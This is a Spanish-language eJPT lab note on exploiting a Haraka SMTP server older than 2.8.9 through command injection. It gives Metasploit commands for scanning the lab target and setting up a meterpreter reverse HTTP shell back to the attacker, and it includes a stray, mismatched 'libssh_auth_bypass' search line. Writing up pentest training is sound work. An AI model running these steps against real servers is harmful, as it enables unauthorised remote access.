---
title: "SMTP - Explotación con MSF"
aliases:
  - "SMTP - MSF Exploit"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/metasploit
  - tipo/lab
lang: es
---

# 🔬 SMTP - Explotación con MSF

[Inicio](../../../README.md) › [eJPT](../../README.md) › [2. Pentesting de Host y Red](../README.md) › [The Metasploit Framework](../3-metasploit.md)

## Lab 1

> [!example] 🔬 [Vulnerable SMTP Server](https://www.attackdefense.com/challengedetails?cid=715)
> - IP objetivo: `192.109.36.3`
> - Explotar el objetivo con el módulo adecuado de Metasploit Framework
> - [Haraka < 2.8.9 - Remote Command Execution](https://www.exploit-db.com/exploits/41162)

```bash
ip -br -c a
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 192.109.36.3
setg RHOST 192.109.36.3
workspace -a SMTP_haraka
```

- Realizar un escaneo con `nmap` directamente dentro de MSF

```bash
db_nmap -sV -O 192.109.36.3
```

![db_nmap -sV -O 192.109.36.3](assets/image-20230416143927400.png)

```bash
search libssh_auth_bypass
use exploit/linux/smtp/haraka
info
# Description:
#   The Haraka SMTP server comes with a plugin for processing 
#   attachments. Versions before 2.8.9 can be vulnerable to command 
#   injection
options
set SRVPORT 9898
set email_to root@attackdefense.test
set payload linux/x64/meterpreter_reverse_http
set LHOST eth1
set LPORT 8080
run

# This is a NON-staged payload
```

![Metasploit - exploit/linux/smtp/haraka](assets/image-20230416144316805.png)

------
